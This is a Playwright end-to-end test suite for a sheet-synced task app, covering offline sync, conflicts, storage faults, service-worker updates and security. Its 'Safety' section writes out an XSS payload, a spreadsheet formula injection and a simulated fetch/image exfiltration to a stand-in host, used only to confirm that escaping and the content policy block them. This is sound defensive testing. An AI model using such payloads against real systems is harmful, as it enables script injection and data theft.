// What must never go wrong: nothing the owner enters is lost, doubled or overwritten, and the app opens offline. Runs the app in Chrome against
// the real Code.gs (mock-backend.js), in well under a minute; e2e.js covers every screen and takes minutes. Needs Playwright, Chrome and openssl.
// One area alone, by part of its name: node test/app.test.js offline
const { execSync } = require('child_process'), vm = require('vm'), fs = require('fs');
const load = () => { try { return require('playwright'); } catch (e) { return require(execSync('npm root -g').toString().trim() + '/playwright'); } };
const { chromium } = load(), { ok, same, area, finish } = require('./check'), { start } = require('./server'), mock = require('./mock-backend');

const APP = 'https://app.test/index.html', SHEET_URL = 'https://script.google.com/macros/s/TEST/exec';
/** The sheet: Code.gs over in-memory tabs, with every request kept in calls. */
class Sheet {
  constructor() { this.sb = mock.load(); this.key = this.sb.props.KEY; this.calls = []; }
  call(body) { this.calls.push(JSON.parse(body)); this.sb.__e = { postData: { contents: body } }; return JSON.parse(vm.runInContext('doPost(__e)', this.sb).text); }
  tab(name) { return this.sb.sheets.find(s => s.name === name); }
  /** A tab's rows as objects by header. */
  rows(name) { const tab = this.tab(name), head = tab.getRange(1, 1, 1, 40).getValues()[0].filter(Boolean); return tab.rowsOf().filter(r => r.some(c => c !== '')).map(r => Object.fromEntries(head.map((h, i) => [h, r[i] === undefined ? '' : r[i]]))); }
  tasks() { return this.rows('Tasks'); }
  task(title) { const f = this.tasks().filter(t => t.Title === title); if (f.length > 1) throw new Error(f.length + ' rows for ' + title); return f[0]; }
}

(async () => {
  const { ctl, port, stop } = await start();
  const exe = process.env.CHROME_PATH || process.env.CHROME || ['/usr/bin/google-chrome', '/usr/bin/chromium'].find(f => fs.existsSync(f));
  const browser = await chromium.launch({ executablePath: exe, args: ['--no-sandbox', '--no-proxy-server', '--ignore-certificate-errors', '--host-resolver-rules=MAP * 127.0.0.1:' + port] });
  const errors = [];

  /** A fresh device. o: sheet (share one between devices), connected (false for a first run), pc, worker (allow the service worker). */
  async function open(o = {}) {
    const s = ctl.sheet = o.sheet || new Sheet(); ctl.down = false; ctl.fault = null; ctl.change = null;
    const cx = await browser.newContext(Object.assign({ ignoreHTTPSErrors: true, locale: 'en-US', serviceWorkers: o.worker ? 'allow' : 'block' },
      o.pc ? { viewport: { width: 1280, height: 800 } } : { viewport: { width: 390, height: 780 }, isMobile: true, hasTouch: true }));
    cx.setDefaultTimeout(8000);
    if (o.connected !== false) await cx.addInitScript(c => { if (location.host === 'app.test' && !localStorage.getItem('docket.conn')) localStorage.setItem('docket.conn', c); }, JSON.stringify({ url: SHEET_URL, key: s.key }));
    return { s, cx, p: await tab(cx) };
  }
  async function tab(cx) {
    const p = await cx.newPage(); p.on('pageerror', e => errors.push(String(e)));
    p.on('console', m => { if (/Content Security Policy/i.test(m.text())) errors.push(m.text()); });
    await p.goto(APP); await idle(p); return p;
  }
  const idle = p => p.waitForFunction(() => typeof S === 'object' && !S.busy);
  const send = async p => { await idle(p); await p.evaluate(() => sync()); await idle(p); };
  const add = async (p, title) => { await p.locator('[data-a="addopen"]:visible').first().click(); await p.fill('#draft', title); await p.keyboard.press('Enter'); };
  const go = (p, t) => p.locator('.tabs [data-a="tab"][data-v="' + t + '"]:visible').click();
  const mine = (p, title) => p.evaluate(t => { const f = S.tasks.filter(x => x.t === t); return f.length === 1 ? f[0] : f.length ? f.length + ' copies' : null; }, title);
  const stored = (p, title) => p.evaluate(t => JSON.parse(localStorage.getItem('docket.v1') || '{"tasks":[]}').tasks.filter(x => x.t === t).length, title);
  const waiting = p => p.evaluate(() => Object.keys(S.dirty).length);
  const status = async p => (await p.locator('.stat:visible').first().textContent()).trim();
  const edit = (p, title, patch) => p.evaluate(([t, x]) => { touch(S.tasks.find(k => k.t === t), x); clearTimeout(syncTimer); render(); }, [title, patch]);

  await area('Connecting', async () => {
    const { p, s, cx } = await open({ connected: false });
    await add(p, 'Task A'); same([await status(p), s.calls.length, await stored(p, 'Task A')], ['Not connected', 0, 1], 'before connecting, a task is kept on the device and nothing is sent');
    const join = async code => { await p.evaluate(() => { S.ui.settings = true; render(); }); await p.fill('#code', code); await p.click('[data-a="connect"]'); await idle(p); };
    for (const c of ['not a code', 'note#key', 'http://other.test/exec#key']) await join(c); same([s.calls.length, ctl.strays.filter(x => /^other/.test(x)), await p.evaluate(() => localStorage.getItem('docket.conn'))], [0, [], null], 'something that is not a connection code is refused, and nothing is sent to it');
    await join(SHEET_URL + '#wrong'); ok(/key was refused/.test(await p.evaluate(() => S.err)), 'a wrong key is refused, with the reason'); same([s.tasks().length, await stored(p, 'Task A')], [0, 1], 'and neither side changes');
    await join(SHEET_URL + '#' + s.key); same([!!s.task('Task A'), await waiting(p), await stored(p, 'Task A')], [true, 0, 1], 'connecting sends what was added before');
    const s2 = ctl.sheet = new Sheet(); await join(SHEET_URL + '#' + s2.key); same(!!s2.task('Task A'), true, 'moving to a new sheet takes the tasks along');
    await cx.close();
  });

  await area('Adding, changing, finishing', async () => {
    const { p, s, cx } = await open(); await add(p, 'Task A');
    await p.waitForFunction(() => !S.busy && !Object.keys(S.dirty).length); const r = s.task('Task A');
    same([r.Status, r.Tier, r.ID === (await mine(p, 'Task A')).id], ['Open', 'Active', true], 'a new task reaches the sheet by itself, once, under the ID the device gave it');
    await go(p, 'all'); const row = () => p.locator('#main .row', { hasText: 'Task A' }).first();
    await row().locator('[data-a="open"]').first().click(); await p.fill('#dNotes', 'Line one\nLine two'); await p.evaluate(() => document.activeElement.blur()); await send(p);
    same(s.task('Task A').Notes, 'Line one\nLine two', 'a note reaches the sheet as typed, with its line break');
    await p.evaluate(() => { S.ui.detail = ''; S.ui.dwrite = false; render(); }); await row().locator('[data-a="flip"]').first().click(); await send(p);
    same([s.task('Task A').Status, !!s.task('Task A')['Done at']], ['Done', true], 'ticking it marks it done in the sheet'); 
    await p.evaluate(() => { const t = S.tasks.find(x => x.t === 'Task A'); setStatus(t, 'open'); }); same((await mine(p, 'Task A')).doneAt, '', 'reopening clears the finish time on the device'); await send(p); same([s.task('Task A').Status, s.task('Task A')['Done at']], ['Open', ''], 'and in the sheet');
    same(await p.evaluate(() => {
      const now = Date.now, random = Math.random; let k = 0; const at = now(); Date.now = () => at; Math.random = () => Math.floor(k++ / 3) / 1000;   // one instant, and every draw comes up three times
      const made = [1, 2, 3, 4, 5].map(n => newTask({ t: 'Step ' + n }).id); Date.now = now; Math.random = random; return new Set(made).size;
    }), 5, 'tasks made in the same instant never share an ID'); await send(p); same(s.tasks().filter(t => /^Step/.test(t.Title)).length, 5, 'so all of them reach the sheet');
    await cx.close();
  });

  await area('Offline and lost replies', async () => {
    const { p, s, cx } = await open(); await add(p, 'Task A'); await send(p); ctl.down = true;
    await add(p, 'Task B'); await edit(p, 'Task A', { tier: 'Prio' }); await send(p);
    same([await waiting(p), await stored(p, 'Task B'), !!s.task('Task B')], [2, 1, false], 'with no connection, a new task and a change wait on the device');
    ok(/2 changes? waiting|waiting/i.test(await status(p)), 'and the status says so', await status(p));
    ctl.down = false; await p.close(); const p2 = await tab(cx); await p2.waitForFunction(() => !S.busy && !Object.keys(S.dirty).length);
    same([!!s.task('Task B'), s.task('Task A').Tier], [true, 'Prio'], 'after closing and reopening the app both arrive, once');

    ctl.fault = 'lost'; await add(p2, 'Task C'); await send(p2); same([!!s.task('Task C'), await waiting(p2)], [true, 1], 'when the reply is lost the change stays waiting');
    ctl.fault = null; await send(p2); same([s.tasks().filter(t => t.Title === 'Task C').length, await waiting(p2), (await mine(p2, 'Task C')).status], [1, 0, 'open'], 'and sending it again does not enter it twice');

    ctl.fault = 'hold'; await edit(p2, 'Task C', { t: 'Task C first' }); await p2.evaluate(() => { sync(); }); await p2.waitForFunction(() => S.busy);
    await edit(p2, 'Task C first', { t: 'Task C second' }); await add(p2, 'Task D'); ctl.release(); await idle(p2);
    same([!!(await mine(p2, 'Task C second')), !!(await mine(p2, 'Task D'))], [true, true], 'a change made while a sync is running is not undone by its reply'); await send(p2);
    same([!!s.task('Task C second'), !!s.task('Task D'), s.tasks().length], [true, true, 4], 'and goes up at the next sync');
    await cx.close();
  });

  await area('Two devices', async () => {
    const a = await open(), s = a.s; await add(a.p, 'Task A'); await add(a.p, 'Task B'); await send(a.p);
    const b = await open({ sheet: s }); same([!!(await mine(b.p, 'Task A')), !!(await mine(b.p, 'Task B'))], [true, true], 'the second device gets the first one’s tasks');
    await edit(a.p, 'Task A', { tier: 'Archived' }); await a.p.waitForTimeout(20); await edit(b.p, 'Task A', { tier: 'Prio' }); await edit(b.p, 'Task B', { status: 'done', doneAt: new Date().toISOString() });
    await send(b.p); await send(a.p); same([s.task('Task A').Tier, (await mine(a.p, 'Task A')).tier], ['Prio', 'Prio'], 'the later change wins, even when the earlier one arrives last');
    same([(await mine(a.p, 'Task B')).status, await waiting(a.p)], ['done', 0], 'a task finished on one is finished on the other');
    await edit(a.p, 'Task A', { place: 'Place A' }); await send(a.p); await send(b.p); same((await mine(b.p, 'Task A')).place, 'Place A', 'and changes travel back');
    const rows = s.tab('Tasks').rowsOf(); s.tab('Tasks').putRows(rows.filter(r => !r.includes('Task B'))); await send(a.p); same([await mine(a.p, 'Task B'), !!(await mine(a.p, 'Task A'))], [null, true], 'a row deleted in the sheet leaves the devices too, alone');
    await a.cx.close(); await b.cx.close();
  });

  await area('Answers that are not data', async () => {
    const { p, s, cx } = await open(); await add(p, 'Task A'); await send(p); await edit(p, 'Task A', { tier: 'Prio' }); const held = () => Promise.all([mine(p, 'Task A').then(t => t && t.tier), waiting(p), stored(p, 'Task A')]);
    ctl.fault = 'page'; await send(p); same(await held(), ['Prio', 1, 1], 'a web page in place of data changes nothing on the device'); ok(/unexpected/.test(await p.evaluate(() => S.err)), 'and is reported');
    ctl.fault = null; const k = s.sb.props.KEY; s.sb.props.KEY = 'changed'; await send(p); same(await held(), ['Prio', 1, 1], 'nor does a refused key'); s.sb.props.KEY = k;
    const real = s.call; s.call = () => ({ ok: false, error: 'Busy' }); await send(p); same([...await held(), await p.evaluate(() => S.err)], ['Prio', 1, 1, 'Busy'], 'nor an error from the script, which is shown'); s.call = real;
    await send(p); same([s.task('Task A').Tier, await waiting(p), await status(p)], ['Prio', 0, 'Synced'], 'the next sync delivers the change and clears the error');
    await cx.close();
  });

  await area('Storage full or damaged', async () => {
    const { p, s, cx } = await open(); await add(p, 'Task A'); await send(p); ctl.down = true;
    await p.evaluate(() => { const set = Storage.prototype.setItem; window.room = () => { Storage.prototype.setItem = set; }; Storage.prototype.setItem = () => { throw new Error('full'); }; });
    await add(p, 'Task B'); same([!!(await mine(p, 'Task B')), await stored(p, 'Task B')], [true, 0], 'on a full device a new task stays on screen');
    const note = () => p.locator('.toast').textContent();
    ok(/^Added Task B.*not saved on this device/.test(await note()), 'and the message says that it is not saved', await note());
    await p.evaluate(() => { touch(S.tasks.find(t => t.t === 'Task B'), { place: 'Place A' }); render(); }); ok(/^Not saved on this device: its storage is full/.test(await note()), 'a change without a message of its own gets one', await note());
    await p.evaluate(() => { finish(S.tasks.find(t => t.t === 'Task A')); render(); }); ok(/^Done.*not saved on this device/.test(await note()), 'finishing a task says so too, and keeps its Undo', await note());
    ok(await p.locator('.toast', { hasText: 'Undo' }).count() === 1 && /could not save/.test(await p.evaluate(() => S.err)), 'and Settings gives the reason');
    ctl.down = false; await send(p); same(!!s.task('Task B'), true, 'it still reaches the sheet'); await p.evaluate(() => room()); await add(p, 'Task C'); ok(/^Added Task C/.test(await note()) && !/not saved/i.test(await note()), 'with room again the usual message returns', await note()); await send(p);
    await p.evaluate(() => { localStorage.setItem('docket.v1', '{"tasks":[{"id'); parked = true; }); await p.close(); const p2 = await tab(cx); await send(p2);
    same([!!(await mine(p2, 'Task A')), !!(await mine(p2, 'Task B')), s.tasks().length], [true, true, 3], 'damaged storage does not stop the app; everything comes back from the sheet');
    await cx.close();
  });

  await area('Two copies open', async () => {
    const { p, s, cx } = await open(); await add(p, 'Task A'); await send(p); const p2 = await tab(cx);
    ok(/open in another/i.test(await p.locator('body').textContent()), 'the older copy is covered'); const n = s.calls.length;
    await p.evaluate(() => { newTask({ t: 'Ghost' }); save(); return sync(); }); same([s.calls.length, await stored(p2, 'Ghost')], [n, 0], 'and neither saves nor sends');
    await add(p2, 'Task B'); await send(p2); await p.evaluate(() => { unpark(); render(); }); await idle(p);
    same([!!(await mine(p, 'Task B')), await mine(p, 'Ghost'), await p2.evaluate(() => parked)], [true, null, true], 'taking over reads the newest state and covers the other copy');
    await cx.close();
  });

  await area('Safety', async () => {
    const bad = '<img src=x onerror="window.hacked=1">', { p, s, cx } = await open();
    await add(p, 'Task ' + bad); await p.evaluate(b => { const t = S.tasks[0]; touch(t, { place: b, wh: 'Out', label: b, notes: '</textarea>' + b, date: todayISO(), time: '09:00', why: b, pair: b }); render(); }, bad); await send(p);
    for (const t of ['today', 'home', 'buy', 'all']) if (await p.locator('.tabs [data-v="' + t + '"]:visible').count()) await go(p, t);
    await p.locator('#main .row', { hasText: 'onerror' }).first().locator('[data-a="open"]').first().click(); await p.waitForTimeout(200);
    same(await p.evaluate(() => [window.hacked === undefined, document.querySelectorAll('img').length]), [true, 0], 'code in a title, place, label, note or reason is shown as text and never runs');
    s.sb.cals[''].createEvent('=HYPERLINK("https://other.test")', new Date(), new Date(Date.now() + 36e5)); await p.evaluate(() => { S.ui.detail = ''; }); await add(p, '=1+1'); await send(p); same(s.task('=1+1') && s.task('=1+1').Title, '=1+1', 'a title that starts with an equals sign stays text in the sheet');
    // Suppose the escaping failed one day: the policy still stops the code, and stops the tasks leaving the device.
    const r = await cx.newPage(); await r.goto(APP); await idle(r);
    same(await r.evaluate(async x => {
      document.querySelector('#app').insertAdjacentHTML('beforeend', x); const el = document.createElement('script'); el.textContent = 'window.hacked = 1'; document.body.append(el);
      const sent = await fetch('https://other.test/take?t=1', { mode: 'no-cors' }).then(() => 'sent', () => 'blocked'); new Image().src = 'https://other.test/take?t=2';
      await new Promise(f => setTimeout(f, 300)); return [window.hacked === undefined, sent];
    }, bad), [true, 'blocked'], 'injected code does not run, and nothing can be sent to another site'); same(ctl.strays.filter(x => /^other\.test\/take/.test(x)), [], 'the other site received nothing'); await r.close();
    const q = await cx.newPage(); await q.goto('https://other.test/frame.html'); await q.waitForTimeout(400); ok(await q.frames()[1].evaluate(() => !document.querySelector('#app .row, #app .hdr') && !/Task/.test(document.body.textContent)), 'inside another site’s page the app shows no task');
    await q.goto('https://app.test/frame.html'); await q.frames()[1].waitForFunction(() => typeof S === 'object' && !S.busy); same(await q.frames()[1].evaluate(() => [document.documentElement.classList.contains('embed'), S.tasks.length]), [true, 2], 'inside a page of its own site it runs');
    await cx.close();
  });

  await area('Offline launch and updates', async () => {
    const { p, s, cx } = await open({ worker: true }); await p.evaluate(() => navigator.serviceWorker.ready); await p.waitForFunction(() => navigator.serviceWorker.controller); await add(p, 'Task A'); await send(p);
    const away = async on => { ctl.down = on; await cx.setOffline(on); }, launch = async () => { await p.reload(); await idle(p); };
    await away(true); await launch(); await go(p, 'all'); ok(await p.locator('#main .row', { hasText: 'Task A' }).count() > 0, 'with no connection the app opens with its tasks');
    same(await p.evaluate(async () => { await document.fonts.load('500 14px Inter'); return document.fonts.check('500 14px Inter'); }), true, 'and its own font');
    await add(p, 'Task B'); await launch(); same([await stored(p, 'Task B'), await waiting(p)], [1, 1], 'a task added offline survives closing the app');
    await away(false); await p.waitForFunction(() => !S.busy && !Object.keys(S.dirty).length); same([!!s.task('Task B'), s.tasks().length], [true, 2], 'and is sent once when the connection returns');
    const has = m => p.evaluate(x => document.documentElement.outerHTML.includes(x), m);
    ctl.change = (f, t) => f === '/index.html' ? t.replace('<title>', '<!--new-page--><title>') : t; await launch(); await p.locator('.toast', { hasText: 'Update ready' }).waitFor();
    ok(!await has('new-page'), 'a new release never replaces the page in use; it offers Reload'); await p.locator('.toast [data-a="toast"]').click(); await p.waitForFunction(() => document.documentElement.outerHTML.includes('new-page')); ok(true, 'and Reload runs it');
    await idle(p); await p.evaluate(async () => { for (const k of ['docket-v0.0.1', 'neighbour-v1']) (await caches.open(k)).put('/x', new Response('x')); });
    ctl.change = (f, t) => f === '/sw.js' ? t.replace(/'docket-v[\d.]+'/, "'docket-v99.0.0'") : t; await p.evaluate(() => navigator.serviceWorker.ready.then(r => r.update()));
    let keys; for (let i = 0; i < 60; i++) { keys = (await p.evaluate(() => caches.keys())).sort(); if (keys.length === 2) break; await p.waitForTimeout(100); }
    same(keys, ['docket-v99.0.0', 'neighbour-v1'], 'a new release clears Docket’s old files and leaves other apps’ files alone');
    await cx.close();
  });

  await area('No errors', () => same(errors.filter(e => !/Framed by another site/.test(e)), [], 'the app raised no script error in any test'));
  await browser.close(); stop(); finish('app');
})().catch(e => { console.error(e); process.exit(1); });
